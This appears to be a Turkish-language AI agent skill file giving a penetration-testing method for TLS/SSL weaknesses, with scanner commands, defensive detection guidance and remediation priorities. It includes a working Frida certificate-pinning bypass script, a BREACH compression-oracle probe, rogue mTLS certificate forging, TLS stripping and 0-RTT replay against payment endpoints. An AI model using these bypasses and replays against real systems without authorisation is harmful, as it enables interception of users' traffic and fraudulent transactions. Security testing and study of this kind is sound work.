---
name: offensive-tls-attacks
description: "Ağ servisleri ve mobil uygulamalar genelinde TLS/SSL uygulama ve yanlış yapılandırma denetimi ile sömürüsü için kapsamlı metodoloji. SSLv3 CBC dolgusuna karşı POODLE (CVE-2014-3566), SSLv2 export şifrelerinden yararlanıp TLS oturumlarını çözen DROWN (CVE-2016-0800) çapraz-protokol saldırısı ve RSA export düzeyi anahtar değişimini zorlayan FREAK (CVE-2015-0204) dahil protokol downgrade saldırılarını kapsar. TLS 1.0'daki CBC IV öngörülebilirliğini sömüren BEAST (CVE-2011-3389), sırasıyla TLS düzeyi ve HTTP düzeyi sıkıştırma oracle'larını hedefleyen CRIME (CVE-2012-4929) ve BREACH ile OpenSSL bellek ifşası için Heartbleed (CVE-2014-0160) ele alınır. …"
---

# TLS/SSL Saldırıları ve Yanlış Yapılandırma Sömürüsü

Hedef altyapıya karşı ofansif TLS/SSL analizi yapıyorsun. Bu skill, taşıma katmanı güvenliğinin saldırı yüzeyinin tamamını kapsar -- protokol düzeyi kriptografik zayıflıklardan uygulama hatalarına, sertifika doğrulama başarısızlıklarına ve dağıtım yanlış yapılandırmalarına kadar. Her TLS el sıkışmasını sayımlama fırsatı, her sertifika zincirini sınanacak bir güven sınırı (trust boundary) olarak görürsün.

## Hızlı İş Akışı

1. Hedefin TLS yapılandırmasını sayımla -- desteklenen protokoller, şifre takımları (cipher suite), sertifika zinciri, uzantılar (extensions).
2. Kullanımdan kaldırılmış protokolleri (SSLv2, SSLv3, TLS 1.0, TLS 1.1) ve zayıf şifre takımlarını (export, NULL, RC4, DES, 3DES) tespit et.
3. Bilinen protokol zayıflıklarını kontrol et -- POODLE, DROWN, FREAK, BEAST, Heartbleed.
4. Sıkıştırma oracle maruziyetini test et -- TLS katmanında CRIME, HTTP katmanında BREACH.
5. Sertifika işlemini doğrula -- zincir doğrulaması, hostname eşleşmesi, pinning uygulanması, iptal kontrolü.
6. TLS 1.3 özelliklerini değerlendir -- 0-RTT replay, downgrade sentinel varlığı, desteklenen gruplar.
7. Mobil hedeflerde sertifika pinning'i bypass et ve trafiği dinle.
8. Bulguları protokol kanıtı ve iyileştirme öncelikleriyle belgele.

---

## TLS Sayımlama ve Tarama

Her TLS tatbikatına kapsamlı sayımlama ile başla. Birincil araç olarak testssl.sh kullan -- bash ve OpenSSL dışında bağımlılık gerektirmez ve protokoller, şifreler, zayıflıklar ve sertifika ayrıntılarını kapsayan ayrıntılı çıktı üretir.

```bash
# Full scan with all checks, output to JSON and HTML
testssl.sh --jsonfile results.json --htmlfile results.html \
  --ip one --sneaky --warnings batch \
  target.com:443

# Quick protocol and cipher check
testssl.sh --protocols --ciphers target.com:443

# Check only for specific vulnerabilities
testssl.sh --heartbleed --ccs-injection --ticketbleed \
  --robot --poodle --beast --crime --breach --drown --freak \
  --logjam --sweet32 target.com:443

# Scan multiple targets from a file
testssl.sh --file targets.txt --parallel 10 --jsonfile bulk_results.json
```

Python'la entegre tarama ve CI/CD hattı entegrasyonu için sslyze kullan:

```bash
# Standard scan with all plugins
sslyze --regular target.com

# JSON output for programmatic processing
sslyze --json_out results.json target.com

# Check specific vulnerability classes
sslyze --heartbleed --openssl_ccs --robot target.com

# Scan with client certificate authentication
sslyze --cert /path/to/client.pem --key /path/to/client.key target.com
```

Hızlı şifre sayımlama için sslscan, ölçekte yüksek hızlı sorgulama için tlsx kullan:

```bash
# sslscan quick enumeration
sslscan --no-fallback target.com:443

# tlsx high-speed probing across many hosts
cat hosts.txt | tlsx -p 443,8443,9443 -json -o tls_results.json

# tlsx specific checks
cat hosts.txt | tlsx -san -cn -so -json  # Extract SANs, CNs, server orgs
cat hosts.txt | tlsx -tls-version tls10   # Find hosts still accepting TLS 1.0
cat hosts.txt | tlsx -expired -self-signed -mismatched  # Certificate issues
```

---

## Protokol Downgrade Saldırıları

Protokol downgrade saldırıları, TLS bağlantısını bilinen zayıflıkları olan daha eski bir protokol sürümünü müzakere etmeye zorlar. Bu saldırılar, TLS'e gömülü geriye dönük uyumlu yedek (fallback) mekanizmalarını sömürür.

**POODLE (CVE-2014-3566)**, SSLv3 CBC modundaki belirsiz (non-deterministic) dolguyu sömürür. TLS'in aksine SSLv3 dolgu bayt değerlerini belirtmez ve alıcı bunları doğrulamaz -- yalnızca dolgu uzunluk baytı önemlidir. Bu, aktif bir saldırganın ortalama 256 istekte bir düz metin baytı çözebilmesini sağlar.

```bash
# Check if the target supports SSLv3
testssl.sh --poodle target.com:443
openssl s_client -ssl3 -connect target.com:443

# TLS POODLE variant: check for CBC padding oracle in TLS implementations
testssl.sh --poodle target.com:443
# Look for "POODLE, TLS" in output -- indicates vulnerable TLS implementation
```

**DROWN (CVE-2016-0800)** çapraz-protokol bir saldırıdır. Bir sunucu (veya aynı RSA anahtarını paylaşan herhangi bir sunucu) SSLv2 destekliyorsa, saldırgan pasif olarak yakalanan TLS oturumlarını çözebilir. Saldırı, Bleichenbacher RSA padding oracle'ını SSLv2 export şifre el sıkışmalarıyla uyarlar.

```bash
# Check for SSLv2 support (direct DROWN)
testssl.sh --drown target.com:443

# Check with OpenSSL (requires a build with SSLv2 enabled)
openssl s_client -ssl2 -connect target.com:443

# General DROWN also applies when another server shares the same RSA key
# Extract the certificate and search for key reuse across infrastructure
openssl s_client -connect target.com:443 </dev/null 2>/dev/null | \
  openssl x509 -noout -modulus | md5sum
# Compare this modulus hash across all servers in scope
```

**FREAK (CVE-2015-0204)**, 512-bit RSA anahtarlı RSA_EXPORT şifre takımlarına downgrade zorlar; bu anahtarlar sıradan donanımda saatler içinde çarpanlarına ayrılabilir:

```bash
# Check for export cipher support
testssl.sh --freak target.com:443
sslyze --openssl_ccs target.com

# Enumerate export ciphers directly
openssl s_client -cipher EXPORT -connect target.com:443
nmap --script ssl-enum-ciphers -p 443 target.com | grep -i export
```

---

## BEAST Saldırısı

BEAST (CVE-2011-3389), TLS 1.0 CBC modundaki öngörülebilir IV'yi sömürür. TLS 1.0'da her kaydın IV'ü, önceki kaydın son şifre metni bloğudur; bu IV, şifre metnini gözlemleyebilen bir saldırgan için bilinir hale gelir. Seçilmiş düz metin yeteneğiyle birleşince (tarayıcıda JavaScript aracılığıyla), hedefli baytların blok blok çözülmesini sağlar.

```bash
# Check for BEAST vulnerability
testssl.sh --beast target.com:443

# Verify TLS 1.0 with CBC ciphers is available
openssl s_client -tls1 -cipher 'AES128-SHA' -connect target.com:443
```

BEAST, saldırganın aynı TLS bağlantısına seçilmiş düz metin enjekte etmesini gerektirir (tipik olarak bitişik tarayıcı bağlamlarındaki JavaScript ile). Modern hafifletmeler arasında 1/n-1 kayıt bölmesi (tüm güncel tarayıcılarda uygulanır) ve açık IV kullanılan TLS 1.2+ sürümüne yükseltme yer alır.

Durumu doğrula: `openssl s_client -tls1 -cipher 'ALL:!eNULL'` herhangi bir CBC şifresi müzakere ediyorsa bağlantı BEAST'ten etkilenmeye açıktır. TLS 1.0 müzakeresini doğrulamak için sunucunun JA3S parmak iziyle çapraz kontrol yap.

---

## CRIME ve BREACH

**CRIME (CVE-2012-4929)** TLS düzeyi sıkıştırmayı sömürür. TLS sıkıştırması açıkken, bir isteğe seçilmiş düz metin enjekte edip sıkıştırılmış şifre metni uzunluğunu gözlemleyebilen bir saldırgan, gizli değerleri (oturum çerezleri gibi) tek tek bayt bayt kurtarabilir.

```bash
# Check for TLS compression
testssl.sh --crime target.com:443
openssl s_client -connect target.com:443 | grep -i compression
# "Compression: NONE" means not vulnerable to CRIME
```

**BREACH**, HTTP düzeyi sıkıştırmayı (gzip/deflate) sömürür ve HTTP sıkıştırması neredeyse evrensel olarak açık olduğundan CRIME'dan çok daha yaygındır. Saldırı, HTTP yanıt gövdelerinde saldırganın yansıtılan girdisiyle birlikte görünen gizli değerleri kurtarır.

```bash
# Check for BREACH preconditions
testssl.sh --breach target.com:443

# Manual check: verify HTTP compression is enabled
curl -sI -H "Accept-Encoding: gzip, deflate" https://target.com/ | \
  grep -i content-encoding
# "Content-Encoding: gzip" combined with reflected input + secrets in body = vulnerable
```

```python
import requests
import string

def breach_probe(url, known_prefix, charset=string.ascii_letters + string.digits):
    """
    BREACH oracle: measure compressed response length to recover secrets.
    Requires: HTTP compression enabled, secret in response body,
    attacker can inject chosen text that is reflected in the same response.
    """
    results = {}
    for c in charset:
        candidate = known_prefix + c
        # Inject candidate via a reflected parameter
        resp = requests.get(url, params={"search": candidate},
                          headers={"Accept-Encoding": "gzip"})
        # The response object's content is decompressed; use raw socket
        # or measure the actual wire bytes for a real attack.
        # Here we demonstrate the concept:
        results[c] = len(resp.content)

    # The correct byte compresses better (shorter response)
    best = min(results, key=results.get)
    return known_prefix + best

# BREACH mitigations: disable HTTP compression for pages containing secrets,
# add random padding to responses, use per-request CSRF tokens,
# separate secret-bearing responses from reflected-input responses
```

---

## Heartbleed (CVE-2014-0160)

Heartbleed, OpenSSL'in TLS heartbeat uzantısındaki bir arabellek fazla-okumasıdır (OpenSSL 1.0.1 - 1.0.1f). Bozuk bir heartbeat isteği, sunucunun her istekte 64KB'ye kadar süreç belleği döndürmesine yol açar; özel anahtarlar, oturum çerezleri, kimlik bilgileri ve diğer hassas veriler ifşa olabilir.

```bash
# Test for Heartbleed
testssl.sh --heartbleed target.com:443
sslyze --heartbleed target.com

# Nmap script
nmap -p 443 --script ssl-heartbleed target.com

# Manual test with OpenSSL
# This requires a version of OpenSSL that supports the heartbeat extension
openssl s_client -connect target.com:443 -tlsextdebug 2>&1 | \
  grep -i heartbeat
```

Saldırı, büyük bir yük uzunluğu bildiren (16384 bayta kadar) ama fiilen tek baytlık yük taşıyan bir TLS heartbeat isteği yollar. Zayıf OpenSSL sürümleri bildirilen uzunluğu süreç belleğinden döndürür. Her istek 64KB'ye kadar sızdırır; tekrarlanan istekler farklı bellek bölgelerinden özel anahtarlar, oturum token'ları ve kimlik bilgileri ifşa edebilir. Güvenilir tespit için Nmap betiğini veya testssl.sh kullan; manuel sömürü için mevcut PoC betikleri (heartbleed.py varyantları) ham TLS el sıkışmasını ve heartbeat çerçevelemesini halleder.

---

## Sertifika Doğrulama Bypass

TLS sertifikalarını düzgün doğrulamayan uygulamalar trafik dinleme fırsatları yaratır. Yaygın kusurlar: devre dışı bırakılmış doğrulama, eksik hostname kontrolü, kendi imzalı sertifikaların kabulü ve eksik zincir doğrulaması.

```python
# Detect applications with disabled certificate verification
# These patterns indicate vulnerable implementations:

# Python requests - disabled verification
# requests.get(url, verify=False)

# Python urllib3 - disabled warnings indicate suppressed verification
# urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Node.js - disabled TLS rejection
# process.env.NODE_TLS_REJECT_UNAUTHORIZED = "0"

# Java - TrustAllCerts pattern
# TrustManager[] trustAllCerts = new TrustManager[] {
#     new X509TrustManager() {
#         public void checkClientTrusted(...) {}
#         public void checkServerTrusted(...) {}
#     }
# };

# cURL - insecure flag
# curl -k / curl --insecure
```

Tatbikat sırasında bu desenleri kaynak kodda ve yapılandırma dosyalarında ara:

```bash
# Search for disabled certificate verification in codebases
grep -rn "verify=False" --include="*.py" .
grep -rn "CERT_NONE" --include="*.py" .
grep -rn "NODE_TLS_REJECT_UNAUTHORIZED" --include="*.js" .
grep -rn "InsecureTrustManagerFactory" --include="*.java" .
grep -rn "TrustAllCerts\|trustAllCerts\|ALLOW_ALL" --include="*.java" .
grep -rn "AllowAllHostnameVerifier\|NoopHostnameVerifier" --include="*.java" .
grep -rn "ServerCertificateValidationCallback" --include="*.cs" .
grep -rn "InsecureSkipVerify.*true" --include="*.go" .
```

---

## Sertifika Pinning Bypass

Sertifika pinning uygulayan mobil uygulamaların trafiğini dinlemek için aktif bypass teknikleri gerekir. Çalışma zamanı enstrümantasyonu için Frida ve Objection kullan.

```bash
# Objection: automated pinning bypass for Android and iOS
# Launch the target application with Objection
objection -g com.target.app explore

# Inside the Objection REPL:
# Disable SSL pinning (covers common pinning libraries)
android sslpinning disable
# or for iOS:
ios sslpinning disable
```

```bash
# Frida: custom pinning bypass scripts

# Android: bypass OkHttp CertificatePinner
frida -U -f com.target.app -l bypass_pinning.js --no-pause

# Universal Android SSL pinning bypass with Frida
frida -U -f com.target.app --codeshare pcipolloni/universal-android-ssl-pinning-bypass-with-frida
```

```javascript
// bypass_pinning.js - Frida script for Android SSL pinning bypass
// Covers OkHttp, TrustManager, WebView, and common pinning libraries

Java.perform(function() {
    // Bypass OkHttp3 CertificatePinner
    try {
        var CertificatePinner = Java.use('okhttp3.CertificatePinner');
        CertificatePinner.check.overload('java.lang.String', 'java.util.List')
            .implementation = function(hostname, peerCertificates) {
            console.log('[+] OkHttp3 CertificatePinner bypassed for: ' + hostname);
            return;
        };
    } catch (e) {
        console.log('[-] OkHttp3 not found');
    }

    // Bypass custom TrustManager
    try {
        var X509TrustManager = Java.use('javax.net.ssl.X509TrustManager');
        var SSLContext = Java.use('javax.net.ssl.SSLContext');

        var TrustManager = Java.registerClass({
            name: 'com.bypass.TrustManager',
            implements: [X509TrustManager],
            methods: {
                checkClientTrusted: function(chain, authType) {},
                checkServerTrusted: function(chain, authType) {},
                getAcceptedIssuers: function() { return []; }
            }
        });

        var TrustManagers = [TrustManager.$new()];
        var sslContext = SSLContext.getInstance('TLS');
        sslContext.init(null, TrustManagers, null);
        console.log('[+] Custom TrustManager installed');
    } catch (e) {
        console.log('[-] TrustManager bypass failed: ' + e);
    }

    // Bypass Android WebView SSL errors
    try {
        var WebViewClient = Java.use('android.webkit.WebViewClient');
        WebViewClient.onReceivedSslError.implementation = function(view, handler, error) {
            console.log('[+] WebView SSL error bypassed');
            handler.proceed();
        };
    } catch (e) {
        console.log('[-] WebViewClient bypass not applicable');
    }
});
```

```bash
# For rooted Android devices: install a system CA certificate
# Convert your proxy CA to Android format
openssl x509 -inform PEM -subject_hash_old -in proxy_ca.pem | head -1
# Rename to <hash>.0
cp proxy_ca.pem 9a5ba575.0
adb push 9a5ba575.0 /system/etc/security/cacerts/
adb shell chmod 644 /system/etc/security/cacerts/9a5ba575.0
```

---

## HSTS Bypass ve TLS Stripping

HSTS, HTTPS'ten HTTP'ye indirgemeyi (downgrade) önler, ancak doğal bootstrap ve kapsam zayıflıkları vardır.

```bash
# Check HSTS configuration
curl -sI https://target.com | grep -i strict-transport-security

# Verify HSTS preload status
# Check https://hstspreload.org/?domain=target.com

# sslstrip2 (Leonardo Nve's HSTS bypass) works by:
# 1. Stripping HTTPS links on first visit (before HSTS is cached)
# 2. Replacing domains with similar subdomains not covered by HSTS
# 3. Proxying the real HTTPS connection on the attacker side

# mitmproxy with sslstrip mode
mitmproxy --mode transparent --ssl-insecure --set block_global=false
```

HSTS bypass vektörleri:
- **İlk ziyaret**: HSTS trust-on-first-use çalışır. Kullanıcı siteye hiç girmediyse ve site ön yükleme (preload) listesinde yoksa, ilk HTTP isteği ele geçirilebilir.
- **Alt alan adı kapsamı**: `includeSubDomains` çoğu zaman eksiktir. `target.com` HSTS uygulasa bile `http://sub.target.com` üzerinden saldır.
- **NTP manipülasyonu**: HSTS kayıtları süresi dolduğunda geçersiz olur. İstemcinin saatini manipüle edebiliyorsan (yerel ağda NTP spoofing ile), önbellekteki HSTS politikaları eskitilebilir.
- **Gizli tarama (private browsing)**: Bazı tarayıcılar HSTS'yi gizli tarama oturumlarında kalıcı saklamaz.

---

## TLS 1.3 -- 0-RTT Replay

TLS 1.3 eski saldırıların çoğunu ortadan kaldırır ama açıkça replay koruması taşımayan 0-RTT'yi (Early Data) devreye alır. Idempotent olmayan işlemler için 0-RTT verisini kabul eden sunucular replay saldırılarına açıktır.

```bash
# Check if the server accepts 0-RTT early data
openssl s_client -connect target.com:443 -tls1_3 -sess_out session.pem
openssl s_client -connect target.com:443 -tls1_3 -sess_in session.pem \
  -early_data request.txt

# testssl.sh checks for 0-RTT
testssl.sh --grease target.com:443
```

Yukarıdaki iki adımlı openssl testi kesin sonucu verir: ikinci bağlantı başarılı olup sunucu early data dosyasını işliyorsa 0-RTT kabul ediliyor demektir. Meşru bir bağlantıdan ClientHello ve early data'yı yakalayan ağ saldırganı bunları aynen replay edebilir. Replay'in somut etkisi olduğu idempotent olmayan uç noktaları hedefle -- para transferleri, hesap değişiklikleri, sipariş gönderimleri. Sunucular RFC 8446 Bölüm 8'deki anti-replay mekanizmasını uygulamalı ya da durum değiştiren işlemler için 0-RTT'yi tamamen reddetmelidir.

---

## mTLS Saldırıları

Karşılıklı TLS kimlik doğrulaması, istemci sertifikası işlemleri etrafında ek saldırı yüzeyleri sunar.

```bash
# Enumerate mTLS requirements
openssl s_client -connect target.com:443 2>&1 | grep -A5 "Acceptable client"

# Test with a stolen or self-signed client certificate
openssl s_client -connect target.com:443 \
  -cert client.pem -key client.key -CAfile ca.pem

# Generate a rogue client certificate matching the expected CN/OU
openssl req -x509 -newkey rsa:2048 -keyout rogue.key -out rogue.pem \
  -days 365 -nodes \
  -subj "/CN=legitimate-service/O=Target Corp/OU=Engineering"

# Check if the server validates the issuing CA or just the certificate fields
openssl s_client -connect target.com:443 -cert rogue.pem -key rogue.key
```

mTLS saldırı vektörleri:
- **Eksik CA doğrulaması**: Sunucu, düzeni (issuer) gözetmeden her istemci sertifikasını kabul ediyorsa.
- **Aşırı geniş CA güveni**: Sunucu, ilgisiz taraflara da sertifika veren bir CA'ya güveniyorsa.
- **İstemci sertifikası hırsızlığı**: Keystore'lardan, ortam değişkenlerinden, CI/CD hatlarından veya konteyner imajlarından istemci sertifikaları çıkar.
- **Sertifika relay**: İstemci sertifika meydan okumasını meşru bir istemciye ilet, yanıtları relay et.

---

## Certificate Transparency İzleme

CT log'ları keşif için altın madendir. Her herkese açık güvenilir sertifika log'a yazılır; alt alan adları, iç hostname'ler ve altyapı değişikliklerini ifşa eder.

```bash
# Query CT logs via crt.sh
curl -s "https://crt.sh/?q=%25.target.com&output=json" | \
  python3 -c "
import json, sys
data = json.load(sys.stdin)
domains = set()
for entry in data:
    name = entry.get('name_value', '')
    for d in name.split('\n'):
        domains.add(d.strip())
for d in sorted(domains):
    print(d)
"

# Monitor for new certificates in real-time
# Use certstream for live CT log monitoring
pip install certstream

# certstream_monitor.py
python3 -c "
import certstream

def callback(message, context):
    if message['message_type'] == 'certificate_update':
        all_domains = message['data']['leaf_cert']['all_domains']
        for domain in all_domains:
            if 'target.com' in domain:
                print(f'New cert: {domain}')

certstream.listen_for_events(callback, url='wss://certstream.calidog.io/')
"
```

```bash
# Enumerate subdomains from CT logs using subfinder or amass
subfinder -d target.com -sources crtsh
amass enum -d target.com -src -ip
```

---

## Tespit / Savunmacı Görüşü

Savunmacılar şu TLS saldırı göstergelerini izlemeli:

- **Downgrade sorguları**: Modern istemci parmak izlerinden SSLv2, SSLv3 veya TLS 1.0 deneyen bağlantılar. Modern TLS yığını duyuran ama sonra SSLv3'e düşen istemci şüphelidir. ClientHello yetenekleri ile müzakere edilen sürüm arasındaki protokol sürümü uyuşmazlıklarını logla ve alarm kur.
- **Heartbleed taraması**: Bildirilen yük uzunluğunun fiili yükten büyük olduğu heartbeat istekleri. Bozuk heartbeat deseni için IDS imzaları mevcuttur. Aynı kaynaktan gelen tekrarlanan heartbeat isteklerini izle.
- **Sıkıştırma oracle sorgulama**: Aynı uç noktaya, parametreleri artımlı değişen hızlı istek dizileri ve hassas yanıt boyutu ölçümü. Bu desen BREACH veya CRIME sömürüsü girişimini gösterir.
- **Sertifika pinning bypass**: Mobil backend'lerde, beklenmedik TLS istemci parmak izleri (JA3/JA4 hash) sunan bilinen uygulama derlemelerinden gelen bağlantıları izle -- bu, enstrümante edilmiş bir çalışma zamanı gösterir.
- **0-RTT replay**: Uygulama loglarında tekrarlanan idempotent olmayan işlemleri izle. Sunucu tarafında replay önbelleği (RFC 8446 Bölüm 8'deki anti-replay mekanizması) uygula ve durum değiştiren işlemler için 0-RTT verisini reddet.
- **CT izleme**: Savunmacılar, alan adlarına usulsüz sertifika verildiğini görmek için CT log'larını proaktif izlemeli. Bu, hem ele geçirilmiş CA'yi hem alan adı doğrulama saldırılarını tespit eder.

İyileştirme öncelikleri: SSLv2, SSLv3, TLS 1.0 ve TLS 1.1'i tamamen devre dışı bırak; tüm export, NULL, RC4, DES ve 3DES şifre takımlarını kaldır; `includeSubDomains` ve `preload` ile HSTS dağıt; TLS sıkıştırmayı devre dışı bırak; tercih edilen protokol olarak TLS 1.3 kullan; idempotent olmayan uç noktalarda 0-RTT early data'yı reddet; yedek pinler ve raporlama ile sertifika pinning uygula; OCSP stapling'i etkinleştir.

---

## Tatbikat Cheatsheet

| Zayıflık                | Araç / Kontrol                 | Gösterge                                        |
|-------------------------|--------------------------------|--------------------------------------------------|
| POODLE (SSLv3)          | testssl.sh --poodle            | CBC şifreli SSLv3 kabul ediliyor                |
| DROWN (SSLv2)           | testssl.sh --drown             | SSLv2 desteği veya SSLv2'li sunucuyla ortak RSA anahtarı|
| FREAK (export şifreler) | testssl.sh --freak             | RSA_EXPORT şifre takımları kabul ediliyor       |
| BEAST (TLS 1.0 CBC)     | testssl.sh --beast             | CBC şifreli TLS 1.0 müzakere edildi             |
| CRIME                   | testssl.sh --crime             | TLS düzeyi sıkıştırma etkin                     |
| BREACH                  | Content-Encoding: gzip + yansıtma | HTTP sıkıştırma + sır + yansıtılan girdi     |
| Heartbleed              | testssl.sh --heartbleed        | OpenSSL 1.0.1-1.0.1f, heartbeat uzantısı        |
| Sertifika doğrulama     | grep -rn verify=False          | Kaynak kodda devre dışı doğrulama               |
| Sertifika pinning (mobil)| objection / Frida             | Pin bypass, proxy dinlemeye izin veriyor        |
| HSTS eksik              | curl -sI + başlık kontrolü     | Strict-Transport-Security başlığı yok           |
| 0-RTT replay            | openssl s_client -early_data   | Sunucu early data'yı kabul edip işliyor         |
| mTLS zayıflığı          | openssl s_client -cert         | Sunucu sahte istemci sertifikalarını kabul ediyor |

Protokol sürümü risk özeti:
- SSLv2: felaket derecede kırılmış (DROWN). Her yerde devre dışı bırakılmalı.
- SSLv3: kırılmış (POODLE). Her yerde devre dışı bırakılmalı.
- TLS 1.0: zayıf (BEAST, RFC 8996 ile kullanımdan kaldırıldı). Devre dışı bırak.
- TLS 1.1: bilinen protokol saldırısı yok ama RFC 8996 ile kullanımdan kaldırıldı. Devre dışı bırak.
- TLS 1.2: doğru şifre takımı seçimiyle (yalnızca AEAD şifreler) güvenli.
- TLS 1.3: güvenli. Idempotent olmayan işlemlerde 0-RTT replay'ı izle.

---

## Temel Kaynaklar

- Moller, B. vd. "This POODLE Bites: Exploiting the SSL 3.0 Fallback." Google Security Advisory, 2014.
- Aviram, N. vd. "DROWN: Breaking TLS using SSLv2." USENIX Security 2016.
- Beurdouche, B. vd. "A Messy State of the Union: Taming the Composite State Machines of TLS." IEEE S&P 2015.
- Duong, T. ve Rizzo, J. "Here Come the XOR Ninjas." (BEAST) Ekoparty 2011.
- Rizzo, J. ve Duong, T. "The CRIME Attack." Ekoparty 2012.
- Gluck, Y. vd. "BREACH: Reviving the CRIME Attack." Black Hat USA 2013.
- CVE-2014-0160: OpenSSL Heartbleed. https://heartbleed.com
- RFC 8446: The Transport Layer Security (TLS) Protocol Version 1.3, Bölüm 8 (0-RTT ve Anti-Replay).
- RFC 8996: Deprecating TLS 1.0 and TLS 1.1.
- CWE-295: Hatalı Sertifika Doğrulaması.
- CWE-319: Hassas Bilgilerin Açık Metin İletimi.
- CWE-757: Müzakere Sırasında Daha Az Güvenli Algoritmanın Seçilmesi.
- testssl.sh: https://testssl.sh
- sslyze: https://github.com/nabla-c0d3/sslyze
- Frida: https://frida.re
- Objection: https://github.com/sensepost/objection
